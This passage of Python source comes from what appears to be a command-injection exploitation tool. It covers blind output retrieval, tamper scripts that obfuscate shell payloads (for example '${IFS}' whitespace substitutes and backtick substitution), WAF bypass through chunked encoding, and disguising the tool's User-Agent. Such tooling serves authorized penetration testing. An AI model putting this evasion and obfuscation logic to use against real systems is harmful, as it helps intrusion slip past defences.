  Whether awk reads a program whose statements are separated by this one.

  >>> awk_separator_usable(";")
  True
  >>> awk_separator_usable(settings.END_LINE.LF)
  True
  >>> [awk_separator_usable(_) for _ in ("&", "&&", "|", "", None)]
  [False, False, False, False, False]
  """
  return separator in (";", settings.END_LINE.LF)

def awk_reverse_program(separator, fold=False):
  """
  That program, written out with the separator the payload is already proving between its statements.

  >>> "|" in awk_reverse_program(";")
  False
  >>> ";" in awk_reverse_program(settings.END_LINE.LF)
  False
  >>> "tolower" in awk_reverse_program(";", fold=True)
  True
  >>> "tolower" in awk_reverse_program(";")
  False
  """
  printed = "print(" + ("tolower(o)" if fold else "o") + ")}"
  return "'" + separator.join(_AWK_REVERSE_STATEMENTS + (printed,)) + "'"

"""
Record the boundary a technique just proved, and put its whitespace at the front of the list.

The boundary itself is what the techniques after this one lead with. The whitespace is promoted on
top of that because everything reached after detection - the shell, file access, the out-of-band
exploit - asks for 'WHITESPACES[0]' rather than for the boundary, and a substitute that had to be
used to prove the injection is just as necessary to use it.
"""
def confirm_boundary(bare_prefix, bare_suffix, separator, whitespace):
  settings.CONFIRMED_BOUNDARY[settings.CHECKING_PARAMETER] = (bare_prefix, bare_suffix, separator, whitespace)
  """
  A pipe proves the injection but cannot carry the retrieval, where the substitution in use holds
  no second one inside it.

  Measuring a command's own output means putting the command inside the expression that counts it,
  which backticks cannot express without escaping every inner pair. Counting the pipeline instead
  would count the newline the other spelling drops, and the retrieval indexes by that count - so it
  is left alone and said out loud rather than answered with nothing and no reason given.
  """
  if blind_retrieval_unavailable(separator) and not settings.PIPE_RETRIEVAL_NOTICE_GIVEN:
    settings.PIPE_RETRIEVAL_NOTICE_GIVEN = True
    warn_msg = "The pipe this finding was confirmed on may not carry the retrieval of a command's "
    warn_msg += "output while the payload is written with backticks, so a character is asked through "
    warn_msg += "it before any output is read. Another substitution reaches both."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  if whitespace and settings.WHITESPACES and settings.WHITESPACES[0] != whitespace:
    settings.WHITESPACES = [whitespace] + [_ for _ in settings.WHITESPACES if _ != whitespace]

"""
Whether a boundary proves the injection without carrying the retrieval of a command's output: the pipe, where the substitution cannot nest.

>>> blind_retrieval_unavailable("|") == (not substitution_nests())
True
>>> blind_retrieval_unavailable(";")
False
"""
def blind_retrieval_unavailable(separator):
  return separator in (settings.PIPE_SEPARATOR, settings.PIPE_SEPARATOR * 2) and not substitution_nests()

# Said once per parameter: execution is confirmed, and the output cannot be read back through the finding.
def output_unavailable_notice(vuln_parameter, timed=False):
  if vuln_parameter in settings.OUTPUT_UNAVAILABLE_SAID:
    return
  settings.OUTPUT_UNAVAILABLE_SAID.add(vuln_parameter)
  warn_msg = "Command execution on parameter '" + str(vuln_parameter) + "' was confirmed, but the output of a command cannot be "
  if timed:
    warn_msg += "retrieved through the time-based technique: it was confirmed on a pipe ('|'), which cannot carry the "
    warn_msg += "measuring of an output while commands are substituted with backticks."
  else:
    warn_msg += "retrieved through the boolean-based technique: a character asked for through the pipe ('|') it was "
    warn_msg += "confirmed on, with commands substituted with backticks, did not come back."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

# Takes back, whole, a blind finding whose boundary cannot carry the retrieval, so the passes ahead can look for one that can; settle_held_findings() puts it back if none does.
# A time-based one only where the pipes are about to be tried with '$( )' ("timed").
def set_aside_unreadable_findings(mark, pending, identified_before, timed=False):
  new_points = settings.CONFIRMED_INJECTION_POINTS[mark:]
  blind = (settings.INJECTION_TECHNIQUE.BOOLEAN_BASED,) + ((settings.INJECTION_TECHNIQUE.TIME_BASED,) if timed else ())
  if not new_points or settings.LOAD_SESSION or any(row[0] not in blind for row in new_points):
    return None
  # A '--tamper' that names the script is the user's own choice of substitution, not the run's to withdraw.
  named = bool(menu.options.tamper and "backticks" in menu.options.tamper.lower())
  boundary = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  if not boundary or not blind_retrieval_unavailable(boundary[2]):
    return None
  held = {"points": list(new_points), "boundary": boundary, "parameter": settings.CHECKING_PARAMETER, "tampers": tamper_state(),
          "actions": settings.PENDING_POST_DETECTION_ACTIONS[pending[0]:], "proofs": settings.PROOF_EXECUTORS[pending[1]:],
          "os_shell": settings.PENDING_OS_SHELL_ENTRY if settings.PENDING_OS_SHELL_ENTRY != pending[2] else None,
          "identified": settings.IDENTIFIED_COMMAND_INJECTION}
  settings.CONFIRMED_INJECTION_POINTS = settings.CONFIRMED_INJECTION_POINTS[:mark]
  for row in new_points:
    setattr(settings, _STATE_BY_TECHNIQUE[row[0]], False)
  del settings.PENDING_POST_DETECTION_ACTIONS[pending[0]:]
  del settings.PROOF_EXECUTORS[pending[1]:]
  settings.PENDING_OS_SHELL_ENTRY = pending[2]
  settings.IDENTIFIED_COMMAND_INJECTION = identified_before
  if not settings.CONFIRMED_INJECTION_POINTS:
    settings.INJECTION_CHECKER = False
  del settings.CONFIRMED_BOUNDARY[settings.CHECKING_PARAMETER]
  # The passes ahead are written with '$( )', the substitution that nests, and the finding waits; one the user named stays, and the passes ahead look for a separator that carries the retrieval through it.
  if not named:
    settings.AUTO_TAMPER = [_ for _ in settings.AUTO_TAMPER if _ != "backticks"]
    settings.MULTI_ENCODED_PAYLOAD = [_ for _ in settings.MULTI_ENCODED_PAYLOAD if _ != "backticks"]
    settings.TAMPER_SCRIPTS["backticks"] = False
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
  warn_msg = "The finding on " + settings.CHECKING_PARAMETER + " is set aside while the remaining passes are tried for a boundary that can carry the retrieval."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  return held

# Whether the pipes are worth one more pass written with '$( )': the backtick retry left its substitution behind, and through
# it a pipe proves a time-based finding without reading its output and gives the tempfile-based technique no payload at all.
def pipes_need_nesting(held_findings):
  if not may_retry_pipes():
    return False
  if held_findings:
    return timed_finding_held(held_findings)
  return using_backticks() and "backticks" not in settings.MULTI_ENCODED_PAYLOAD and technique_selected("f")

# Not where the run was told what to write its payloads with, nor where the sink is not a POSIX shell's.
def may_retry_pipes():
  return not (settings.USER_APPLIED_TAMPER or menu.options.tamper or menu.options.eval_sink) and settings.TARGET_OS != settings.OS.WINDOWS

def timed_finding_held(held_findings):
  return any(row[0] == settings.INJECTION_TECHNIQUE.TIME_BASED for held in held_findings for row in held["points"])

# Once every pass has had its turn: a readable finding made meanwhile replaces what was set aside, and where there is none it stands as it was.
def settle_held_findings(held_findings):
  if not held_findings:
    return
  if injection_techniques_status() is not False:
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "A boundary that can carry the retrieval was found, so the finding set aside is discarded."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    del held_findings[:]
    return
  for held in held_findings:
    settings.CONFIRMED_INJECTION_POINTS.extend(held["points"])
    for row in held["points"]:
      setattr(settings, _STATE_BY_TECHNIQUE[row[0]], True)
    settings.PENDING_POST_DETECTION_ACTIONS.extend(held["actions"])
    settings.PROOF_EXECUTORS.extend(held["proofs"])
    if held["os_shell"] is not None and settings.PENDING_OS_SHELL_ENTRY is None:
      settings.PENDING_OS_SHELL_ENTRY = held["os_shell"]
    settings.CONFIRMED_BOUNDARY[held["parameter"]] = held["boundary"]
    settings.IDENTIFIED_COMMAND_INJECTION = held["identified"]
    settings.INJECTION_CHECKER = True
    restore_tamper_state(held["tampers"])
    warn_msg = "No other pass found a boundary that can carry the retrieval, so the finding on " + held["parameter"] + " stands: command execution is confirmed, and output is read through it only where a character asked for comes back."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  del held_findings[:]

"""
Undo a per-character obfuscation (obf_char inserted before each letter) on any whole word that settings.IGNORE_TAMPER_TRANSFORMATION says must survive intact (e.g. shell keywords like 'if'/'then').
"""
def tamper_restore_ignored_words(payload, obf_char):
  for word in sorted(settings.IGNORE_TAMPER_TRANSFORMATION, key=len, reverse=True):
    obf_word = "".join(obf_char + char if re.match(settings.TAMPER_MODIFICATION_LETTERS, char) else char for char in word)
    if obf_word != word and obf_word in payload:
      payload = payload.replace(obf_word, word)
  whitespace = current_whitespace()
  pattern = r"\b(for|read)" + re.escape(whitespace) + r"((?:" + re.escape(obf_char) + r")?\w(?:(?:" + re.escape(obf_char) + r")?\w)*)"
  return re.sub(pattern, lambda x: x.group(1) + whitespace + x.group(2).replace(obf_char, ""), payload)

"""
Apply a letter-modification regex only outside double-quoted spans (Windows/cmd.exe only) -
caret (and similar per-letter escapes) has no effect inside double quotes, so applying it there
just corrupts literal quoted text (e.g. "tokens=*", "powershell.exe ...") instead of obfuscating it.
"""
def tamper_modify_letters_outside_quotes(payload, repl):
  parts = re.split(r'("[^"]*")', payload)
  return "".join(part if part.startswith('"') else re.sub(settings.TAMPER_MODIFICATION_LETTERS, repl, part) for part in parts)

"""
Apply "transform" outside single-quoted spans only - single quotes suppress expansion, so anything injected there stays literal and corrupts the argument.
"""
def tamper_outside_single_quotes(payload, transform):
  # cmd.exe gives a single quote no meaning of its own, so a span in them is not a literal to be
  # left alone - the whitespace inside a 'for /f' command would go out unencoded.
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return transform(payload)
  parts = re.split(r"('[^']*')", payload)
  return "".join(part if part.startswith("'") else transform(part) for part in parts)

# A quoted span or an escaped character, and inside a double-quoted one what is still code rather than part of the literal.
TAMPER_QUOTED_SPAN = r"""(\\.|'[^']*'|"(?:[^"\\]|\\.)*")"""
TAMPER_QUOTED_CODE = re.compile(r"\$\((?P<substitution>[^()]*)\)|`(?P<backticks>[^`]*)`")

"""
Apply "transform" to everything but the text a quote makes a literal of.

'tamper_outside_single_quotes' leaves a double-quoted span to be rewritten, which is right for a
substitute the shell reads back as the character it replaced. A whitespace one is not among those:
'${IFS}' written between two words is the gap between them, while the same thing written between
two words of a double-quoted literal is three characters of that literal - so a request line built
as "GET /x HTTP/1.0" arrives as something no server is going to answer. The literal is left to
itself here, and only the substitutions inside it are walked, each being a payload of its own.

Only the payload's own quotes are read that way. A boundary's quote answers one the application
opened, so the span it appears to open runs the other way round - what is inside it is the shell's
code and what is outside is the application's string - and pairing it with one of the payload's own
would read both backwards. The two ends are held aside first, by what 'PAYLOAD_EDGES' was last told
they are, and rewritten on their own.
"""
def tamper_outside_quoted_text(payload, transform):
  # cmd.exe gives a single quote no meaning of its own, for the reason given just above.
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return transform(payload)
  opening, closing = settings.PAYLOAD_EDGES
  # Held aside only while they are still there to recognise: a script that has already rewritten
  # one of the two ends has made the payload something this cannot take apart, and the walk below
  # is what the whole of it gets.
  if (opening or closing) and payload.startswith(opening) and payload.endswith(closing) and \
     len(payload) > len(opening) + len(closing):
    return transform(opening) + \
           tamper_outside_quoted_text(payload[len(opening):len(payload) - len(closing)], transform) + \
           transform(closing)
  if menu.options.eval_sink or settings.EVAL_BASED_STATE:
    return _tamper_outside_language_strings(payload, transform)
  return _tamper_outside_shell_quotes(payload, transform)

# A string of the language a code injection is written in, or a command between its backticks.
TAMPER_LANGUAGE_SPAN = r"""(`(?:[^`\\]|\\.)*`|'(?:[^'\\]|\\.)*'|"(?:[^"\\]|\\.)*")"""

# The strings are left as they are; a command in PHP's or Ruby's backticks is read out of them, and only its own gaps are rewritten.
def _tamper_outside_language_strings(payload, transform):
  def rewritten(span):
    if hasattr(settings.EVAL_GRAMMAR, "without_spaces"):
      return settings.EVAL_GRAMMAR.without_spaces(span)
    if not span.startswith("`") or not hasattr(settings.EVAL_GRAMMAR, "backtick_command"):
      # The language itself reads its own escape back as the space, so a filter on the character does not see one.
      return span if span.startswith("'") else span.replace(settings.SINGLE_WHITESPACE, getattr(settings.EVAL_GRAMMAR, "ESCAPED_SPACE", settings.SINGLE_WHITESPACE))
    text = span[1:-1]
    command = settings.EVAL_GRAMMAR.backtick_command(text)
    if settings.EVAL_GRAMMAR.backticked(command) != text:
      return "`" + _tamper_outside_shell_quotes(text, transform) + "`"
    return "`" + settings.EVAL_GRAMMAR.backticked(_tamper_outside_shell_quotes(command, transform)) + "`"
  parts = re.split(getattr(settings.EVAL_GRAMMAR, "STRING_SPAN", TAMPER_LANGUAGE_SPAN), payload)
  return "".join(rewritten(part) if index % 2 else transform(part) for index, part in enumerate(parts))

def _tamper_outside_shell_quotes(payload, transform):
  parts = re.split(TAMPER_QUOTED_SPAN, payload)
  # Alternating: what the split was made on lands on the odd positions, the text between on the even.
  for index, part in enumerate(parts):
    if index % 2 == 0:
      parts[index] = transform(part)
    elif part.startswith("\""):
      parts[index] = TAMPER_QUOTED_CODE.sub(lambda match: _tamper_quoted_code(match, transform), part)
  return "".join(parts)

# One substitution out of a double-quoted literal, walked by the same rules as the payload around
# it - a quote of its own inside it is a quote like any other, and is held to itself the same way.
def _tamper_quoted_code(match, transform):
  if match.group("substitution") is not None:
    return "$(" + _tamper_outside_shell_quotes(match.group("substitution"), transform) + ")"
  return "`" + _tamper_outside_shell_quotes(match.group("backticks"), transform) + "`"

# A whitespace substitute that is only a separator once the shell has expanded it ('${IFS}',
# '$IFS$9'), as against one that is a separator character in its own right (a tab, a '%20').
TAMPER_EXPANDED_BLANK = "$"
# What stands in for one of those where it would not be read as the gap it is written for. A tab is
# settled as that gap at the point a keyword is, before anything expands, and is still not the
# space whichever filter the substitute is there for took away.
TAMPER_PARSED_BLANK = "\t"
# A command's own assignments, which such a substitute cannot be written after: the words of an
# assignment are the one place a shell does no field splitting, so what expands to a separator
# there is read as more of the value rather than as the end of it. A substitution opens a word of
# its own, so a value reaching into one is not this - what follows it is split as usual.
TAMPER_ASSIGNMENTS = re.compile(r"(?:\A|[;&|`\n(])(?:\s*[A-Za-z_]\w*=[^\s;&|`\n()]*)+\Z")

# A redirection, with or without the file it names.
TAMPER_BLANK_AFTER = r"[<>][&|]?\s*[^\s;&|<>()]*\Z"

def tamper_blank_allowed(blank, part, start, end):
  """
  Whether a whitespace substitute written where this one is would be read as the gap it stands for.

  A separator character of its own always is. An expansion is one only where the shell splits what
  it expanded, and there are places it does not: beside a keyword, which is settled off the
  word as written and so is no keyword at all once something expands next to it; after a command's
  own assignments, whose words are not split; beside a redirection or a bracket, which are read
  before anything expands; and, for '$IFS$9', in front of a digit, which the shell reads together
  with the '$9' as one longer - and equally empty - parameter.
  """
  if not blank.startswith(TAMPER_EXPANDED_BLANK):
    return True
  before = re.search(r"(\w+)\Z", part[:start])
  after = re.match(r"\A(\w+)", part[end:])
  if (before and before.group(1) in settings.SHELL_KEYWORDS) or \
     (after and after.group(1) in settings.SHELL_KEYWORDS):
    return False
  # A bracket, an assignment and a redirection with its file are settled off the line as written as well.
  if re.search(TAMPER_BLANK_AFTER, part[:start]) or re.match(r"\s*\d+[<>]", part[end:]) or \
     (re.match(r"\s*(?:\(|[A-Za-z_]\w*\+?=)", part[end:]) and re.search(r"[;&|\n(!<>]\s*\Z", part[:start])) or \
     (re.search(r"\)\s*\Z", part[:start]) and re.match(r"\s*[;&|\n)<>]", part[end:])) or \
     re.match(r"\s*\(\s*\)", part[end:]):
    return False
  # The braces of a group are keywords as well.
  if re.search(r"(?:\A|[\s;&|()])[{}]\s*\Z", part[:start]) or re.match(r"\s*[{}](?:[\s;&|)<>]|\Z)", part[end:]):
    return False
  # The '!' that negates a pipeline is a keyword too, read only where a command begins.
  if re.search(r"(?:\A|[;&|`\n(])!\Z", part[:start]):
    return False
  if TAMPER_ASSIGNMENTS.search(part[:start]):
    return False
  return not (blank.endswith("$9") and after and after.group(1)[:1].isdigit())

# Whether the shell tells the two sides of a gap apart without one: an operator ends a word by itself.
def tamper_blank_needless(part, start, end):
  before, after = part[:start].rstrip(settings.SINGLE_WHITESPACE), part[end:].lstrip(settings.SINGLE_WHITESPACE)
  if re.search(r"[<>][&|]?\Z", before):
    return not re.match(r"[<>(&]", after)
  if re.search(r"[;&|\n]\Z", before):
    return True
  # Two brackets in a row would open an arithmetic of their own.
  return bool(re.match(r"[;&|\n)]", after)) or (before.endswith("(") and bool(re.match(r"\w", after))) or \
         (before.endswith(")") and bool(re.match(r"[<>]", after)))

# Every space in one span of shell code written as the substitute. Where that one would not be read as
# the gap it stands for the gap is left out, or is a tab where the shell cannot do without.
def tamper_blanks(part, blank):
  def written(match):
    if tamper_blank_allowed(blank, part, match.start(), match.end()):
      return blank
    return "" if tamper_blank_needless(part, match.start(), match.end()) else TAMPER_PARSED_BLANK
  return re.sub(re.escape(settings.SINGLE_WHITESPACE), written, part)

"""
What a gap is spelled with in the payload a tamper script is handed, as a pattern.

The substitute is written in before any script runs, so a shape spelled with a space finds none of
what it was built to find: the script goes on being reported as applied while rewriting nothing at
all. Two spellings come back from that substitution rather than one - the run's own, and the tab it
falls back on where an expansion would not be read as the gap it stands for - and a plain space is
kept among them for what a script has already written itself.
"""
def tamper_blank_pattern():
  blank = current_whitespace()
  if blank == settings.SINGLE_WHITESPACE:
    return r"[ \t]"
  return "(?:" + re.escape(blank) + "|" + re.escape(TAMPER_PARSED_BLANK) + r"| )"

# A shape written out with spaces, as a pattern that finds it however this run spells a gap - or
# leaves it out, which it may do beside an operator.
def blank_tolerant(shape):
  gap, expanded = tamper_blank_pattern(), current_whitespace().startswith(TAMPER_EXPANDED_BLANK)
  def spelled(match):
    if match.group(0) != settings.SINGLE_WHITESPACE:
      return re.escape(match.group(0))
    beside = shape[:match.start()].rstrip()[-1:] + shape[match.end():].lstrip()[:1]
    return gap + ("?" if expanded and re.search(r"[;&|<>()]", beside) else "")
  return re.sub(r"(?s).", spelled, shape)

"""
Interleave obf_char before each tamper-modification-letter match (Unix-only) - the shared logic behind backslashes/dollaratsigns/singlequotes.
"""
def interleave_char_tamper(payload, obf_char):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return payload
  letters = re.compile(TAMPER_SHELL_NAME + "|" + settings.TAMPER_MODIFICATION_LETTERS)
  payload = tamper_outside_quoted_text(payload, lambda part: letters.sub(lambda x: obf_char + x[0] if x.group(1) else x[0], part))
  return tamper_restore_ignored_words(payload, obf_char)

# A variable where it is read or given its value: a name the shell knows only as it is written.
TAMPER_SHELL_NAME = r"\$\(\((?:[^()]|\([^()]*\))*\)\)|\$\{[^}]*\}|\$[A-Za-z_]\w*|(?<![\w-])[A-Za-z_]\w*(?=\+?=)"

# Spans a shell-span transformation must not reach into, held aside while the payload is rewritten.
SHELL_SPAN_HELD = "\x00%d\x00"
SHELL_SPAN_HELD_REGEX = r"\x00(\d+)\x00"

# A name the shell assigns to rather than reads: it is spelled out or it is not a name at all. The
# separator is whatever the payload was built with, a held-aside '${IFS}' among it.
TAMPER_ASSIGNED_NAME = r"\b(?:for|read)(?:\s|" + SHELL_SPAN_HELD_REGEX + r")*$"

def tamper_shell_feature_note():
  """
  What a run that found nothing was asking of the target's shell, where it asked for more than a
  plain one has. Such a target answers exactly as an unaffected one does, so nothing else in the
  run distinguishes "not injectable" from "not injectable the way this script needs".
  """
  applied = sorted(name for name in settings.SHELL_FEATURE_TAMPERS if settings.TAMPER_SCRIPTS.get(name))
  if not applied:
    return ""
  needs = " and ".join("'" + name + "' needs " + settings.SHELL_FEATURE_TAMPERS[name] for name in applied)
  plural = len(applied) > 1
  return (" The tamper script" + ("s in use ask" if plural else " in use asks") + " more of the shell than a "
          "strict POSIX one has (" + needs + "), and a target without it answers as if nothing were injectable.")

def tamper_rewrite_user_command(payload, tamper_name):
  """
  The user's command as every script that rewrites it leaves it, written into the payload once.

  Each of these used to reach back to the untouched payload when it could not find the command
  where it expected it, which is what happens the moment another one has already rewritten it -
  so whichever ran second threw the first one's work away and they could not be combined. The
  chain is built here instead, in the order the scripts are listed, and only the first of them
  still running writes it in; the rest find their own work already done.
  """
  rewriters = [name for name in settings.COMMAND_REWRITERS if settings.TAMPER_SCRIPTS.get(name)]
  if not rewriters or rewriters[0] != tamper_name:
    return payload
  command = settings.USER_APPLIED_CMD
  for name in rewriters:
    command = importlib.import_module(tamper_module_path(name)).rewrite_command(command)
  if command == settings.USER_APPLIED_CMD:
    return payload
  # Read out of the payload as it stands, never out of the one the run started with: the scripts
  # work in order, and a script that has already hidden this command is one whose work reaching back
  # past it would throw away. Where the command is no longer there to find, there is nothing here to
  # do - which is the answer, not a reason to start again from the original.
  found = command_in(payload)
  if found:
    applied = applied_cmd(payload)
    command = command if applied == settings.USER_APPLIED_CMD else backtick_text(command)
    payload = re.sub(blank_tolerant(applied), lambda match: command, payload)
    # The substitute goes back on what the command was written into, and on the same terms the
    # request itself puts it on: a quoted literal is the string the payload meant to send, not a
    # place where one word ends and the next begins.
    if len(settings.WHITESPACES) != 0 and settings.WHITESPACES[0] != settings.SINGLE_WHITESPACE:
      rewrite = (tamper_outside_single_quotes if settings.WHITESPACES[0] in settings.DECODED_WHITESPACES
                 else tamper_outside_quoted_text)
      payload = rewrite(payload, lambda part: tamper_blanks(part, settings.whitespace_as_written(settings.WHITESPACES[0])))
  return payload

def tamper_word_kept(word, preceding=""):
  """
  Whether a word has to reach the target spelled exactly the way the payload wrote it.

  A POSIX shell decides what is a keyword before it takes any quoting off, so a keyword spelled
  any other way arrives as a plain word and the payload loses the loop or the branch it was built
  around. The same goes for a name being assigned to, which is why what comes before the word is
  worth passing in. Windows needs none of this - cmd.exe takes its carets off first, and reads
  what is left as the keyword it is - which is why every caller here is a Unix-only script.
  """
  if word in settings.IGNORE_TAMPER_TRANSFORMATION:
    return True
  return bool(re.search(TAMPER_ASSIGNED_NAME, preceding))

def tamper_shell_spans(payload, transform, nested=False, literal=False):
  """
  Hand each span of the payload that the shell reads as code to "transform", innermost first.

  A script rewriting shell syntax has to know which parts of a payload are shell syntax. Single
  quotes suppress everything inside them; double quotes suppress all but a substitution, which is
  a payload of its own and is walked by the same rules before being held aside as one word.
  Arithmetic and parameter expansions are held aside whole - they carry no command, but they do
  carry the brackets and comparisons a transformation is apt to mistake for punctuation of its own.

  "transform" is called as transform(text, nested), where "nested" says whether the start of the
  text is a command position - true inside a substitution, false at the top level, where what
  comes first is the parameter's own value rather than a command.
  """
  parts, held, index = [], [], 0
  while index < len(payload):
    if payload.startswith("$((", index) or payload.startswith("${", index):
      opening, closing = ("(", ")") if payload[index + 1] == "(" else ("{", "}")
      # Counted rather than searched for: one expansion nests inside another in the payloads that
      # take a string apart a character at a time, and the first close there ends the inner one.
      depth, end = 0, index + 1
      while end < len(payload):
        if payload[end] == opening:
          depth += 1
        elif payload[end] == closing:
          depth -= 1
          if depth == 0:
            break
        end += 1
      end = min(end, len(payload) - 1)
      parts.append(SHELL_SPAN_HELD % len(held))
      held.append(payload[index:end + 1])
      index = end + 1
    elif payload.startswith("$(", index):
      depth, end = 1, index + 2
      while end < len(payload) and depth:
        if payload[end] == "(":
          depth += 1
        elif payload[end] == ")":
          depth -= 1
        end += 1
      parts.append(SHELL_SPAN_HELD % len(held))
      held.append("$(" + tamper_shell_spans(payload[index + 2:end - 1], transform, nested=True) + ")")
      index = end
    # Inside double quotes a single one is a character like any other.
    elif payload[index] in ("`", "\"") or (payload[index] == "'" and not literal):
      quote = payload[index]
      end = payload.find(quote, index + 1)
      # One that nothing closes opens no span of its own.
      if end == -1:
        parts.append(quote)
        index += 1
        continue
      inner = payload[index + 1:end]
      # Double quotes do not stop a substitution being code of its own, so the walk goes on inside
      # them - but the text around it is a literal, and is left to itself. Single quotes stop both.
      if quote == "`":
        inner = tamper_shell_spans(inner, transform, nested=True)
      elif quote == "\"":
        inner = tamper_shell_spans(inner, transform, nested=True, literal=True)
      parts.append(SHELL_SPAN_HELD % len(held))
      held.append(quote + inner + quote)
      index = end + 1
    else:
      parts.append(payload[index])
      index += 1
  walked = "".join(parts)
  if not literal:
    walked = transform(walked, nested)
  return re.sub(SHELL_SPAN_HELD_REGEX, lambda x: held[int(x.group(1))], walked)

"""
Whether a parameter that gave nothing is worth asking again around a filter. Not on a target that answers
an ordinary request with an error page and every payload with the same one: no filter shows there, and
each pass costs what the first did. Its status under '--ignore-code' has it asked in full.
"""
def worth_another_pass():
  if settings.ORDINARY_ERROR_CODE is None or settings.ERROR_PAGE_REACTED:
    return True
  if not settings.UNREACTIVE_PAGE_SAID:
    settings.UNREACTIVE_PAGE_SAID = True
    info_msg = "The target answers every request with the same '" + str(settings.ORDINARY_ERROR_CODE) + "' page, so the tests are not repeated "
    info_msg += "around a possible filter (use option '--ignore-code=" + str(settings.ORDINARY_ERROR_CODE) + "' to have them repeated)."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  return False

# Whether the parameter's own value may break the command line by itself, so that what stands behind it is never read.
def value_may_break_the_line():
  """
  >>> state, settings.TESTABLE_VALUE = settings.TESTABLE_VALUE, "Mozilla/5.0 (X11)"
  >>> value_may_break_the_line()
  True
  >>> settings.TESTABLE_VALUE = "a-1.example/b"
  >>> value_may_break_the_line()
  False
  >>> settings.TESTABLE_VALUE = state
  """
  # Of these two headers the name is what stands in for the value.
  value = menu.options.agent if settings.USER_AGENT_INJECTION else menu.options.referer if settings.REFERER_INJECTION else settings.TESTABLE_VALUE
  return re.search(r"[^\w.,:@/+=-]", str(value or "").replace(settings.INJECT_TAG, "")) is not None

"""
Whether a substitution written with backticks is one the target could even be asked about.

Only where the substitution is the shell's to make: 'cmd.exe' has no backtick, and an interpreter
is handed a program rather than a shell line. And only while the scripts in use are ours to choose.
"""
def may_retry_through_backticks():
  return not menu.options.interpreter and settings.TARGET_OS != settings.OS.WINDOWS and \
         not (settings.USER_APPLIED_TAMPER or menu.options.tamper) and \
         "backticks" not in settings.MULTI_ENCODED_PAYLOAD

"""
Whether to ask the target the same question again with the substitution written as backticks.

Every command substitution written here is opened with '$', the heuristic's own probe included, and
so is the '${IFS}' a filtered whitespace is first worked around with - so a single filter on that
one character refuses all of them, and what gets reported is a parameter that is not injectable
rather than one that was asked the wrong way. A backtick opens the same substitution and is a
different character.

Asked once and held for the run, the way the other retry consents are: what is being answered is
whether another pass around an obstacle is worth its cost at all, which is the same answer for
every target.
"""
def backtick_retry_consent():
  if settings.BACKTICK_RETRY_CHOICE is None:
    message = "Do you want " + settings.APPLICATION + " to try again in case a dollar sign ('$') is being "
    message += "filtered (e.g. by using a tamper script that substitutes through backticks instead)? [Y/n] "
    settings.BACKTICK_RETRY_CHOICE = common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO
  return settings.BACKTICK_RETRY_CHOICE

"""
Whether to answer the detected WAF/IPS with evasion, asked once and kept for the rest of the run.
A tamper script provided by the user is left alone - the combination is their call, not ours.
"""
def waf_evasion_consent():
  # The answer is held for the run, while what it is about is the target in hand.
  if not settings.WAF_ENABLED:
    return False
  if settings.WAF_EVASION_CONSENT is None:
    # The evasion is only ours to choose while the user has not chosen one of their own.
    if menu.options.skip_waf or settings.USER_APPLIED_TAMPER or menu.options.tamper:
      return False
    message = "Do you want " + settings.APPLICATION + " to try bypassing it? [Y/n] "
    settings.WAF_EVASION_CONSENT = common.read_input(message, default="Y", check_batch=True).lower() != "n"
    persist_waf_finding()
  # Answered here or in the run this one was resumed from - either way, what the request says about
  # itself is the first thing to answer, and is answered once.
  if settings.WAF_EVASION_CONSENT:
    neutralize_request_fingerprint()
  return settings.WAF_EVASION_CONSENT

"""
A browser's User-Agent, drawn from the list switch '--random-agent' reads.
"""
def random_user_agent():
  return random.choice(common.load_list_from_file(settings.USER_AGENT_LIST, "user-agent list"))

"""
Take this tool's name off the request itself, once the protection in front of the target is being
answered. A filter reading the "User-Agent" has already settled what to do with the request before
anything it carries is looked at, so no amount of rewriting the payload is an answer to one.

What the user settled themselves is left alone, and so is a header the parameter is being injected
through: the rest of the fingerprint is then left to match whatever that says.
"""
def neutralize_request_fingerprint():
  if settings.WAF_EVASION_FINGERPRINT_APPLIED:
    return False
  if settings.USER_AGENT_INJECTION or menu.options.requestfile or menu.options.logfile or \
     menu.options.agent != settings.DEFAULT_USER_AGENT:
    return False
  settings.WAF_EVASION_FINGERPRINT_APPLIED = True
  settings.BROWSER_LIKE_HEADERS = True
  menu.options.agent = random_user_agent()
  info_msg = "Making the request read as a browser's, so it does not name " + settings.APPLICATION + " itself."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "The HTTP " + settings.USER_AGENT + " header value is '" + menu.options.agent + "'."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  return True

"""
Frame the payload as chunks, which hides it from a filter without changing what the target
receives. This says nothing about the target's operating system, so it can be used right away.
"""
def apply_waf_transport_evasion():
  if menu.options.chunked or not settings.USER_DEFINED_POST_DATA or not waf_evasion_consent():
    return False
  menu.options.chunked = True
  settings.WAF_EVASION_APPLIED = "chunked"
  # Persistent connections cannot carry a chunked body, so that choice has to be revisited.
  init_keep_alive()
  info_msg = "Turning on chunked transfer-encoding, to get the payload past it."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  return True

# Take the evasion back, where the ordinary request was refused with it too: 'state' is what waf_evasion_state() took before it.
def withdraw_waf_evasion(state):
  if str(settings.ORDINARY_ERROR_CODE) in settings.WAF_BLOCK_HTTP_CODES and settings.WAF_ENABLED:
    settings.WAF_ENABLED, settings.WAF_IDENTIFIED = False, None
    from src.utils import session_handler
    session_handler.forget_waf_status(settings.TARGET_NETLOC)
  if not settings.WAF_EVASION_APPLIED:
    return
  menu.options.chunked, menu.options.tamper, tampers = state
  restore_tamper_state(tampers)
  settings.WAF_EVASION_APPLIED, settings.WAF_EVASION_TIER = "", 0
  settings.WAF_BLOCKS_SINCE_EVASION, settings.WAF_EVASION_ESCALATED = 0, False
  init_keep_alive()

def waf_evasion_state():
  return menu.options.chunked, menu.options.tamper, tamper_state()

"""
Turn on the tamper scripts that suit the target, once its operating system is known.
